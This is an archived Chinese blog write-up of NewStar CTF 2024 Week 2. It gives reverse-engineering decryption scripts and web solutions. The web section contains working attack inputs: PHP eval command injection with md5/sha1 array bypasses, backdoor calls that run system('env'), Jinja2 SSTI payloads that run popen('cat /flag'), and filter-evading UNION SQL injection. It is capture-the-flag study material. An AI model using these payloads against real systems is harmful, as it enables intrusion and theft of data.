---
title: 2024CtfNewStar Week2 Re&Web-wp
author: huanghunr
blog_name: huanghunr's Blog
blog_url: https://blog.huanghunr.top/
source_url: https://blog.huanghunr.top/2024/10/26/CtfNewStar-Week2-wp
published_at: '2024-10-25'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- re
- WriteUp
summary: CTFNewStar2024 Week2 题目Re和Web的Witeup
license: 版权归原作者所有
content_hash: sha256:59ceb9685921c03e6350e02a1ed74be9f46bd465b475936d79f36f9535965623
---

> **原文标题**：2024CtfNewStar Week2 Re&Web-wp
> **作者 / 博客**：huanghunr（[huanghunr's Blog](https://blog.huanghunr.top/)）
> **原文链接**：<https://blog.huanghunr.top/2024/10/26/CtfNewStar-Week2-wp>
> **发布日期**：2024-10-25 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Reverse

[(✿･ω･)/原题](https://pan.baidu.com/s/1B9yk8TUxxE-I7zb4FUD8Cw?pwd=d0rs)

## drink_tea

查壳后丢进ida，在main函数中发现加密函数，密钥和加密后的密文。分析加密函数，发现tea加密的特征deltea值，于是把密钥的值按d变为dd形式的数据，拿到4个密钥，然后提取出密文写脚本解密，把加密过程反过来就行。脚本如下。

```c
#include <stdio.h>

int __fastcall dec(unsigned int* input, unsigned int* key_1);

int main() {
   unsigned char m[32] = {
        0x78, 0x20, 0xF7, 0xB3, 0xC5, 0x42, 0xCE, 0xDA,
        0x85, 0x59, 0x21, 0x1A, 0x26, 0x56, 0x5A, 0x59,
        0x29, 0x02, 0x0D, 0xED, 0x07, 0xA8, 0xB9, 0xEE,
        0x36, 0x59, 0x11, 0x87, 0xFD, 0x5C, 0x23, 0x24
    };
    unsigned int key[4] = {0x636C6557, 0x54656D6F, 0x77654E6F, 0x72617453};

    for (int i = 0; i < 32; i += 8) {
        dec((unsigned int*)&m[i],key);
    }

    for (int i = 0; i < 32; i++) {
        printf("%c", m[i]);
    }
    return 0;
}

int __fastcall dec(unsigned int* input, unsigned int* key_1)
{
    __int64 result;
    unsigned int input2;
    unsigned int input_add2;
    int delta;
unsigned int i;

    input2 = *input;
    input_add2 = input[1];
    delta = -1640531527 * 32;

    for (i = 0; i < 0x20; ++i)
    {
        input_add2 -= (key_1[3] + (input2 >> 5)) ^ (delta + input2) ^ (key_1[2] + 16 * input2);
        input2 -= (key_1[1] + (input_add2 >> 5)) ^ (delta + input_add2) ^ (*key_1 + 16 * input_add2);
        delta += 1640531527;
    }
    *input = input2;
    input[1] = input_add2;
    return 0;
}
```

---

## Dirty_flowers

查壳后丢进ida32，提示花指令。发现有两处爆红，发现是以call和ret构造的花指令，直接nop掉，在函数入口处按u后再按p，就可以编译了。在main函数中发现了加密函数和key，于是直接写脚本解密。脚本如下（不知道为什么编译器识别密钥有13位，其实数下来就12位），输出结果就是flag

```c
#include <stdio.h>

int main() {
	int v3[36] = { 0 };
	v3[0] = 2;
	v3[1] = 5;
	v3[2] = 19;
	v3[3] = 19;
	v3[4] = 2;
	v3[5] = 30;
	v3[6] = 83;
	v3[7] = 31;
	v3[8] = 92;
	v3[9] = 26;
	v3[10] = 39;
	v3[11] = 67;
	v3[12] = 29;
	v3[13] = 54;
	v3[14] = 67;
	v3[15] = 7;
	v3[16] = 38;
	v3[17] = 45;
	v3[18] = 85;
	v3[19] = 13;
	v3[20] = 3;
	v3[21] = 27;
	v3[22] = 28;
	v3[23] = 45;
	v3[24] = 2;
	v3[25] = 28;
	v3[26] = 28;
	v3[27] = 48;
	v3[28] = 56;
	v3[29] = 50;
	v3[30] = 85;
	v3[31] = 2;
	v3[32] = 27;
	v3[33] = 22;
	v3[34] = 84;
	v3[35] = 15;

	char key[] = "dirty_flower";
	int len = 12;
	for (int i = 0; i < 36; i++)
	{
		int a = i % len;
		v3[i] ^= key[a];
	}
	for (int i = 0; i < 36; i++) {
		printf("%c", v3[i]);
	}
}
```

---

## UPX

用die查看发现带壳，于是用upx脱壳，丢入ida,发现RC4加密函数。还有密钥，发现密文data为空，于是用linux进行调试，在比较处断点，发现data的值，这样就得到了密文。想了一下决定用网站进行解密，于是把密钥先转化成十进制（脚本如下），把输出结果用[https://gs.jisuanla.com/decimal-to-ascii.html转化为ascii码，然后进行base64编码，最后用在线网站进行解密https://www.mklab.cn/utils/rc4。](https://gs.jisuanla.com/decimal-to-ascii.html%E8%BD%AC%E5%8C%96%E4%B8%BAascii%E7%A0%81%EF%BC%8C%E7%84%B6%E5%90%8E%E8%BF%9B%E8%A1%8Cbase64%E7%BC%96%E7%A0%81%EF%BC%8C%E6%9C%80%E5%90%8E%E7%94%A8%E5%9C%A8%E7%BA%BF%E7%BD%91%E7%AB%99%E8%BF%9B%E8%A1%8C%E8%A7%A3%E5%AF%86https://www.mklab.cn/utils/rc4%E3%80%82)

flag{Do_you_know_UPX?}

```c
#include<stdio.h>

int main() {
    unsigned char data[23] = {
    0xC4, 0x60, 0xAF, 0xB9, 0xE3, 0xFF, 0x2E, 0x9B, 0xF5, 0x10, 0x56, 0x51, 0x6E, 0xEE, 0x5F, 0x7D,
    0x7D, 0x6E, 0x2B, 0x9C, 0x75, 0xB5 };

    for (int i = 0; i < 22; i++) {
        printf("%d,", data[i]);
    }

}
```

---

## Ezencrypt

先找到main函数，发现里面对输入得数据进行了加密。仔细分析，明文tx被Enc函数加密，然后调用enc中得check方法对密文进行检验。在Enc中我们发现明文先是被AES加密再用base64编码，然后在调用check时，加密后的密文又被传入一个位于native的doEncCheck的函数中。所以提取so文件在ida中查看。在ida中我们发现了doEncCheck函数，但是它先调用了一个enc函数与密钥进行了简单的异或，然后enc函数最后又调用了一个encc函数，分析encc函数发现类似于RC4加密，密钥与enc相同，最后再由doEncCheck函数把加密后的密文与正确的密文进行比对返回结果。
所以解密顺序就是先解密encc然后是enc再是AES，脚本如下，输出的是被base64编码的被AES加密的密。
进行AES解密，能看到密钥被放在了MainActivity.title里面，用([https://www.mklab.cn/utils/aes)进行解密，得到结果就是flag。](https://www.mklab.cn/utils/aes)%E8%BF%9B%E8%A1%8C%E8%A7%A3%E5%AF%86%EF%BC%8C%E5%BE%97%E5%88%B0%E7%BB%93%E6%9E%9C%E5%B0%B1%E6%98%AFflag%E3%80%82)

flag{0hh_U_kn0w_7h15_5ki11}

```c
#include <stdio.h>

const char* init_sbox(const char* key);
unsigned long encc(char* key, char* input);
__int64 __fastcall enc(char* input);

unsigned char sbox[256];
unsigned char key[4] = "meow";

int main() {

    unsigned char input[] = { 0xC2, 0x6C, 0x73, 0xF4, 0x3A, 0x45, 0x0E, 0xBA, 0x47, 0x81, 0x2A, 0x26, 0xF6, 0x79, 0x60, 0x78,
    0xB3, 0x64, 0x6D, 0xDC, 0xC9, 0x04, 0x32, 0x3B, 0x9F, 0x32, 0x95, 0x60, 0xEE, 0x82, 0x97, 0xE7,
    0xCA, 0x3D, 0xAA, 0x95, 0x76, 0xC5, 0x9B, 0x1D, 0x89, 0xDB, 0x98, 0x5D };

    init_sbox(key);
    encc(key, input);
    enc(input);
    for (int i = 0; i < 44; i++) {
        printf("%c", input[i]);
    }

}
__int64 __fastcall enc(char* input)
{
    signed int i; // [xsp+0h] [xbp-20h]
    signed int v3; // [xsp+4h] [xbp-1Ch]

    v3 = 44;
    for (i = 0; i < v3; ++i)
        input[i] ^= key[i % 4];
    return 0;
}
const char* init_sbox(const char* key) {
    int v1;
    unsigned int v2 = 0;
    unsigned int v3 = 0;
    unsigned int i, j;
    size_t key_length;

    key_length = strlen(key);

    for (i = 0; i < 256; ++i) {
        sbox[i] = i;
    }

    for (j = 0; j < 256; ++j) {
        v1 = sbox[j];
        v3 = (v3 + v1 + (unsigned char)key[v2]) % 256;
        sbox[j] = sbox[v3];
        sbox[v3] = v1;
        ++v2;
        if (v2 >= key_length) {
            v2 = 0;
        }
    }

    return key;
}
unsigned long encc(char* key, char* input) {
    unsigned long result;
    unsigned char v3;
    int v4 = 0;
    int v5 = 0;
    int i;
    result = 44;
    for (i = 0; i < result; ++i) {
        v5 = (v5 + 1) % 256;
        v4 = (v4 + sbox[v5]) % 256;

        v3 = sbox[v5];
        sbox[v5] = sbox[v4];
        sbox[v4] = v3;

        input[i] ^= sbox[(sbox[v5] + sbox[v4]) % 256];
    }
    return result;
}
```

---

## Pangbai泰拉记（1）

Die查壳后丢入ida，看到了一堆混淆，f5查看main函数，分析一下看到提示用调试获得flag，还发现flag与key进行了异或，看了下key和flag的值后直接启动调试，此时再看key的值发生了变化，而flag的值也是假的，尝试用没调试时的key解flag，发现也是不行。
想了一下，可能是调试状态的改变使flag和key的值不正确（main函数前面有个检测调试，虽然改变变量的函数没在main里被调用，但是在main函数执行前还有许多的函数会先被调用），所以看异或前两个的值，发现flag的值不变，但是key的值是已经变化了，于是按x找到调用key的函数。
发现key在一个main0的函数中被进行了异或操作，在if判断了是否为调试之类的，然后把key与的两种不同的值进行异或。于是在if的jz处下断点，调试到这里发现ZF的值为0，输出的就是一开始调试的key，所以我们改变ZF的值为1，让key为正确的密钥。
此时在主函数的结束处下断点便于查看flag的值，运行到此直接查看flag的值，按a转为字符串，这就是真的flag了。

---

## Ptrace

题目提示ptrace，发现了father和son两个文件，die查了后用ida分析。
先看father，在main函数中我们发现，他先是创建了一个子进程，然后根据fork函数的特性，子进程打开了名为son的可执行文件，而父进程则监控着子进程，并对子进程传入了一个为3的参数，而后父进程就等待子进程的执行完成，程序结束。
在子进程中我们发现了一个加密函数，把我们输入的s进行了|运算，并与mm判断是否相等。
这时的我们拿到了密文和加密方法，所以直接写脚本解密就行,注意偏移的值是父进程传入的3(猜的)，脚本如下，输出的结果就是flag
flag{Do_you_really_know_ptrace?}

```c
#include <stdio.h>

unsigned char m[32] = {
 0xCC, 0x8D, 0x2C, 0xEC, 0x6F, 0x88, 0xED, 0xEB, 0x2F, 0xED, 0xAE, 0xEB, 0x4E, 0xAC, 0x2C, 0x8D,
 0x8D, 0x2F, 0xEB, 0x6D, 0xCD, 0xED, 0xEE, 0xEB, 0x0E, 0x8E, 0x4E, 0x2C, 0x6C, 0xAC, 0xE7, 0xAF
 };
void dec(const unsigned char* m, unsigned char* flag) {
    for (int i = 0; i < 32; ++i) {
        flag[i] = (m[i] << 3) | (m[i] >> (8 - 3));
    }
}
int main()
{
    unsigned char flag[32];
    dec(m, flag);
    printf("%s", flag);

    return 0;
}
```

---

# Web

## 你能在一秒内打出八句英文吗

开始是先想着用brup抓时间点的包进行post的，查看了源码后发现它记录的是开始的时间戳，而且一些快捷键被禁用了。所以没有办法只能让虫虫来帮我完成这次任务了。虫虫就在下面。
Url1就是开始的页面，url2是在源码中发现的提交时post内容的页面。同时发现提交时的cookie记录了时间戳，所以cookie也要传递到url2。然后在查看源码后定位要输入的英文的位置，获取并以post的方式提交给url2。运行后就可以得到flag。

```py
import requests
from bs4 import BeautifulSoup

url1 = '....../start'
url2 = '....../submit'

import requests
from bs4 import BeautifulSoup

with requests.Session() as session:
    response1 = session.get(url1)
    soup = BeautifulSoup(response1.text, 'html.parser')
    container_div = soup.find('div', {'class': 'container'})
    text_p = container_div.find('p', {'id': 'text'})
    text_content = text_p.text.strip()
    post_data = {
        'user_input': text_content,
    }
    response2 = session.post(url2, data=post_data)

    print(response2.status_code)
```

---

## 遗失的拉链

提示找东西，源代码和请求头看了都没收获，尝试目录扫描，在linux进行扫描，发现网站备份文件[www.zip，直接输入下载到本地，发现有个pizwww.php的文件](http://www.zip,直接输入下载到本地,发现有个pizwww.php的文件/)
转到piz[www.php目录下，按照下载的php文件进行传参，要求我们get一个new的参数和post一个star的参数，要求两个数据不相等但是shal和MD5强相等，直接数组绕过，然后再post参数给cmd让eval()函数执行，同时发现cmd被过滤了flag和cat。](http://www.php目录下,按照下载的php文件进行传参,要求我们get一个new的参数和post一个star的参数,要求两个数据不相等但是shal和md5强相等,直接数组绕过,然后再post参数给cmd让eval()函数执行,同时发现cmd被过滤了flag和cat./)
不过先执行ls /看一下flag的位置，/piz[www.php/?new[]=2121，POST](http://www.php/?new%5B%5D=2121%EF%BC%8CPOST) star[]=adssds&cmd=system(“ls /“);，发现一个flag的文件，想到用tac作为读取命令，用f*进行读取POST star[]=adssds&cmd=system(“tac /f*“);直接拿到flag。
flag{e1b4e109-b24e-4301-b4a0-473153f473c0}

---

## pangbai过家家(2)

根据剧情得到提示“泄露”，推测是git泄露，于是先用dirsearch扫描目录，发现了许多git文件，确定是git泄露，于是用githack获取git文件。
在目录里也没看到什么东西，git log一下也没看出什么，后面想想直接恢复历史版本看一下有没有不同的文件，执行git stash pop，发现有一个叫 BacKd0or.v2d23AOPpDfEW5Ca.php的文件非常可疑于是把这个文件恢复过来看看。dit add BacKd0or.v2d23AOPpDfEW5Ca.php。
打开文件发现这就是剧情中的后门，分析代码，发现需要我们POST一个papa的为TfflxoU0ry7c，后再get一个NewStar_CTF.2024的值不能为Welcome但是正则匹配又要是Welcome，这里想到用换行符进行绕过，同时还要注意因为php的传参规则会把.这类符号转换为下划线导致传参错误，但是在存在”[“时，php只会把”[“转化为”_”，而后面的并不变，所以我们要把第一个下划线改成”[“。
在满足上面条件后我们就可以给call_user_func()函数POST两个参数分别是func为要执行的函数名，arry为函数的参数，这里想到system函数来执行linux系统命令。
刚开始用ls查看文件硬是没有找到flag。后来问学长得知flag还可能藏在环境变量里于用env查看环境变量，flag就在里面。
最终传参：/BacKd0or.v2d23AOPpDfEW5Ca.php/?NewStar[CTF.2024=Welcome%0a
POST papa=TfflxoU0ry7c&func=system&args=env
flag{528f729b-f0c2-4089-86d5-af868a1b736d}

---

## 复读机!

一开始真不知道这是啥玩意，看了官方参考文档，发现是SSTI，尝试输入2，得到2的结果，到此确定是ssti.于是在网上了解了一下并找了一些用内敛函数构成的可以执行系统命令的playload。

```py
{{"".__class__.__base__.__subclasses__()[142].__init__.__globals__[request.args.arg1](request.args.arg2).read()}}&arg1=popen&arg2=ls
```

像上面这类的命令好像被过滤了，提示bot不喜欢上课，推测是class不能有，所以去找一下不带class的playload。
最后发现

```py
{{url_for.__globals__['os'].popen('ls /').read()}}最简洁好用，先寻找flag的位置，发现就在/目录下，于是直接cat /flag。
```

最终playload:

```py
{{url_for.__globals__['os'].popen('cat /flag').read()}}
```

---

## 谢谢皮蛋plus

先用or来查看包裹数据的情况，输入1可以查询到内容，于是输入-1 or 1 =1;#,发现有字符触发了过滤于是用||代替or，还是不行推测可能是空格，所以输入了1 1，发现被过滤，确定就是空格，想到用/**/代替空格，但是手动输入有点麻烦于是写了个脚本把空格转换为/**/(脚本如下)，于是输入-1/**/or/**/1=1;#，发现没有回显结果（估计是没有报错显示），后输入-1”/**/or/**/1=1;#，发现可以正常查询到结果了，根据返回的两个值看推测查询的是两个列的内容。
于是基于此构造联合查询，

```
-1"/**/UNION/**/SELECT/**/1,GROUP_CONCAT(table_name)/**/FROM/**/information_schema.tables/**/WHERE/**/TABLE_SCHEMA=database();#
```

查到Fl4g的表名

```
-1”/**/union/**/select/**/1,group_concat(column_name)/**/from/**/information_schema.columns;#
```

查到列名
根据week1的思路估计又在value里面，所以直接输入

```
-1"/**/union/**/select/**/1,value/**/from/**/Fl4g;#
```

得到的就是flag

```py
def replace(str):
    pstr = str.replace(" ", "/**/")
    return pstr

str = ""   #输入字符串
pstr = replace(str)
print(pstr)
```
